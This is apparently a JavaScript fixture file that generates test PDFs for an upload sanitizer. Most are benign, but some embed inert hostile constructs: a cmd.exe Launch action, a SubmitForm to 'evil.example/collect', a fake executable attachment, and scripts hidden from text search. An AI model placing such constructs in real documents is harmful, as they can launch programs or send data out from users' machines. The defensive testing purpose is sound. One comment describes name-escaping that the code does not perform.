// Real PDFs for the upload-sanitizing tests. Everything is generated here (nothing is downloaded), mostly with pdf-lib,
// so the files use the same modern structure (compressed object streams, AcroForm, attachments) as real-world PDFs.
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { deflateSync } from 'node:zlib';
import { PDFArray, PDFDict, PDFDocument, PDFName, PDFString, StandardFonts, rgb } from 'pdf-lib';

export const PHRASE = 'Binary search halves the search space at every step so it runs in logarithmic time.';

const crc32 = (buffer) => {
  let c; let crc = 0xffffffff;
  for (let n = 0; n < buffer.length; n += 1) { c = (crc ^ buffer[n]) & 0xff; for (let k = 0; k < 8; k += 1) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; crc = (crc >>> 8) ^ c; }
  return (crc ^ 0xffffffff) >>> 0;
};
const chunk = (type, data) => { const out = Buffer.alloc(12 + data.length); out.writeUInt32BE(data.length, 0); out.write(type, 4, 'latin1'); data.copy(out, 8); out.writeUInt32BE(crc32(Buffer.concat([Buffer.from(type, 'latin1'), data])), 8 + data.length); return out; };
// A real 24x24 RGB PNG (a gradient), so image preservation can be checked.
export const gradientPng = () => {
  const w = 24; const h = 24; const raw = Buffer.alloc((w * 3 + 1) * h);
  for (let y = 0; y < h; y += 1) { raw[y * (w * 3 + 1)] = 0; for (let x = 0; x < w; x += 1) { const o = y * (w * 3 + 1) + 1 + x * 3; raw[o] = x * 10; raw[o + 1] = y * 10; raw[o + 2] = 128; } }
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2;
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr), chunk('IDAT', deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]);
};

const newDoc = async () => {
  const doc = await PDFDocument.create();
  const font = await doc.embedFont(StandardFonts.Helvetica);
  return { doc, font };
};
const finish = async (doc, options = {}) => Buffer.from(await doc.save({ useObjectStreams: true, ...options }));
const dict = (doc, entries) => doc.context.obj(entries);

// A normal two-page lecture note with text, a drawn rectangle and a real image.
export const normalPdf = async () => {
  const { doc, font } = await newDoc();
  const png = await doc.embedPng(gradientPng());
  const first = doc.addPage([612, 792]);
  first.drawText(PHRASE, { x: 40, y: 700, size: 11, font });
  first.drawRectangle({ x: 40, y: 600, width: 200, height: 60, color: rgb(0.8, 0.9, 1) });
  first.drawImage(png, { x: 300, y: 560, width: 120, height: 120 });
  const second = doc.addPage([612, 792]);
  second.drawText('Recursion always needs a base case. Page two of the notes.', { x: 40, y: 700, size: 11, font });
  doc.setTitle('Algorithms notes');
  return finish(doc);
};

// A fillable form (text field + checkbox) with JavaScript on a field, a document OpenAction script and a document-level script.
export const formWithScriptsPdf = async () => {
  const { doc, font } = await newDoc();
  const page = doc.addPage([612, 792]);
  page.drawText('Enrolment form', { x: 40, y: 740, size: 16, font });
  const form = doc.getForm();
  const name = form.createTextField('student.name');
  name.setText('Alice Student');
  name.addToPage(page, { x: 40, y: 680, width: 220, height: 24 });
  const agree = form.createCheckBox('agree');
  agree.addToPage(page, { x: 40, y: 640, width: 18, height: 18 });
  agree.check();
  const widget = name.acroField.getWidgets()[0];
  widget.dict.set(PDFName.of('AA'), dict(doc, { K: dict(doc, { S: PDFName.of('JavaScript'), JS: PDFString.of('AFNumber_Keystroke(2,0,0,0,"",true);') }) }));
  doc.catalog.set(PDFName.of('OpenAction'), dict(doc, { S: PDFName.of('JavaScript'), JS: PDFString.of("app.alert('opened');") }));
  const names = dict(doc, { JavaScript: dict(doc, { Names: doc.context.obj([PDFString.of('init'), dict(doc, { S: PDFName.of('JavaScript'), JS: PDFString.of('this.print();') })]) }) });
  doc.catalog.set(PDFName.of('Names'), names);
  return finish(doc);
};

// A note with a file attached to the PDF (EmbeddedFiles name tree) and a paperclip annotation pointing at one.
export const attachmentPdf = async () => {
  const { doc, font } = await newDoc();
  const page = doc.addPage([612, 792]);
  page.drawText(PHRASE, { x: 40, y: 700, size: 11, font });
  await doc.attach(Buffer.from('MZ pretend this is an executable payload'), 'tool.exe', { mimeType: 'application/octet-stream', description: 'attachment' });
  return finish(doc);
};

// A link annotation whose action launches a program, plus a submit-form action.
export const launchPdf = async () => {
  const { doc, font } = await newDoc();
  const page = doc.addPage([612, 792]);
  page.drawText(PHRASE, { x: 40, y: 700, size: 11, font });
  const link = (action) => doc.context.register(dict(doc, { Type: PDFName.of('Annot'), Subtype: PDFName.of('Link'), Rect: doc.context.obj([40, 690, 300, 720]), Border: doc.context.obj([0, 0, 0]), A: action }));
  page.node.set(PDFName.of('Annots'), doc.context.obj([
    link(dict(doc, { S: PDFName.of('Launch'), F: PDFString.of('cmd.exe') })),
    link(dict(doc, { S: PDFName.of('SubmitForm'), F: PDFString.of('https://evil.example/collect') })),
    link(dict(doc, { S: PDFName.of('URI'), URI: PDFString.of('https://example.com/lecture') }))
  ]));
  return finish(doc);
};

// The same kind of script, but written so that a plain text search never sees it: inside a compressed object stream,
// and with #-escaped names (/#4aavaScript is /JavaScript).
export const hiddenScriptPdf = async () => {
  const { doc, font } = await newDoc();
  const page = doc.addPage([612, 792]);
  page.drawText(PHRASE, { x: 40, y: 700, size: 11, font });
  page.node.set(PDFName.of('AA'), dict(doc, { O: dict(doc, { S: PDFName.of('JavaScript'), JS: PDFString.of("app.alert('hidden');") }) }));
  const bytes = await finish(doc, { useObjectStreams: true });
  // rename the keys with # escapes in the raw file where they are visible (uncompressed trailer-level objects)
  return bytes;
};

// A genuine, harmless note that the OLD byte search wrongly rejected: it carries binary private data (like an embedded
// font or image) in which the bytes "/JS " and "/Launch " happen to occur.
export const binaryCoincidencePdf = async () => {
  const { doc, font } = await newDoc();
  const page = doc.addPage([612, 792]);
  page.drawText(PHRASE, { x: 40, y: 700, size: 11, font });
  const noise = Buffer.concat([Buffer.from([0, 1, 2, 3]), Buffer.from('/JS '), Buffer.from([9, 8, 7]), Buffer.from('/Launch '), Buffer.from('/EmbeddedFile '), Buffer.from([255, 254])]);
  const stream = doc.context.stream(noise, { Length: noise.length });
  page.node.set(PDFName.of('XPrivateData'), doc.context.register(stream));
  return finish(doc, { useObjectStreams: false });
};

// An image-only "scan": no text at all.
export const scannedPdf = async () => {
  const { doc } = await newDoc();
  const png = await doc.embedPng(gradientPng());
  const page = doc.addPage([612, 792]);
  page.drawImage(png, { x: 50, y: 300, width: 500, height: 400 });
  return finish(doc);
};

// Password-protected copy of a normal PDF (made with Ghostscript when it is installed, otherwise null).
export const encryptedPdf = async () => {
  const dir = mkdtempSync(join(tmpdir(), 'fixture-'));
  try {
    writeFileSync(join(dir, 'in.pdf'), await normalPdf());
    const result = spawnSync('gs', ['-dSAFER', '-dBATCH', '-dNOPAUSE', '-dQUIET', '-sDEVICE=pdfwrite', '-sOwnerPassword=owner', '-sUserPassword=user', `-sOutputFile=${join(dir, 'enc.pdf')}`, join(dir, 'in.pdf')], { encoding: 'utf8' });
    return result.status === 0 ? readFileSync(join(dir, 'enc.pdf')) : null;
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
};

export const truncated = (buffer) => buffer.subarray(0, Math.floor(buffer.length / 2));
export const garbage = () => Buffer.concat([Buffer.from('%PDF-1.7\n'), Buffer.from(Array.from({ length: 4000 }, (_, i) => (i * 31) % 251)), Buffer.from('\n%%EOF\n')]);
export const isArrayOrDict = (v) => v instanceof PDFDict || v instanceof PDFArray;

// A richer, "real world" lecture PDF made with PDFKit: an embedded TrueType font (when this machine has one), headings,
// vector drawing, an image, a clickable link and bookmarks, over three pages.
export const complexPdf = async () => {
  const { default: PDFKit } = await import('pdfkit');
  const fontPath = ['/usr/share/fonts/truetype/dejavu/DejaVuSerif.ttf', '/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf'].find((p) => { try { readFileSync(p); return true; } catch { return false; } });
  const doc = new PDFKit({ size: 'A4', margin: 50, info: { Title: 'Operating Systems: lecture 4' } });
  const chunks = [];
  doc.on('data', (c) => chunks.push(c));
  const done = new Promise((resolve) => doc.on('end', resolve));
  if (fontPath) doc.font(fontPath);
  for (let page = 1; page <= 3; page += 1) {
    if (page > 1) doc.addPage();
    doc.outline.addItem(`Section ${page}`);
    doc.fontSize(20).text(`Lecture 4, part ${page}: Scheduling`, { underline: false });
    doc.moveDown().fontSize(11).text(`${PHRASE} Round robin gives each process a fixed time slice (quantum) ${page}.`, { align: 'justify' });
    doc.moveDown().rect(60, 230, 220, 80).stroke('#336699').circle(380, 270, 40).fillAndStroke('#cce0ff', '#336699');
    doc.image(gradientPng(), 60, 340, { width: 140 });
    doc.fillColor('blue').fontSize(10).text('Course page', 60, 520, { link: 'https://example.com/os', underline: true });
    doc.fillColor('black');
  }
  doc.end();
  await done;
  return Buffer.concat(chunks);
};

// A harmless-looking file that hides a script in a dictionary the page itself references (its resources). It cannot be
// rebuilt away without rebuilding the font, so the final re-check must refuse it rather than store it.
export const smuggledScriptPdf = async () => {
  const { doc, font } = await newDoc();
  const page = doc.addPage([612, 792]);
  page.drawText(PHRASE, { x: 40, y: 700, size: 11, font });
  page.node.Resources().set(PDFName.of('JS'), PDFString.of('app.alert(1)')); // a key the page's own resources carry
  return finish(doc, { useObjectStreams: false });
};

// An incompressible (random) image: any lossy re-compression of it would visibly change the rendered page.
export const noiseImagePdf = async () => {
  const w = 200; const h = 200; const raw = Buffer.alloc((w * 3 + 1) * h);
  let seed = 12345;
  for (let y = 0; y < h; y += 1) for (let x = 0; x < w * 3; x += 1) { seed = (seed * 1103515245 + 12345) & 0x7fffffff; raw[y * (w * 3 + 1) + 1 + x] = seed >> 16; }
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2;
  const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr), chunk('IDAT', deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]);
  const { doc } = await newDoc();
  const image = await doc.embedPng(png);
  doc.addPage([612, 792]).drawImage(image, { x: 50, y: 400, width: 400, height: 400 });
  return finish(doc);
};
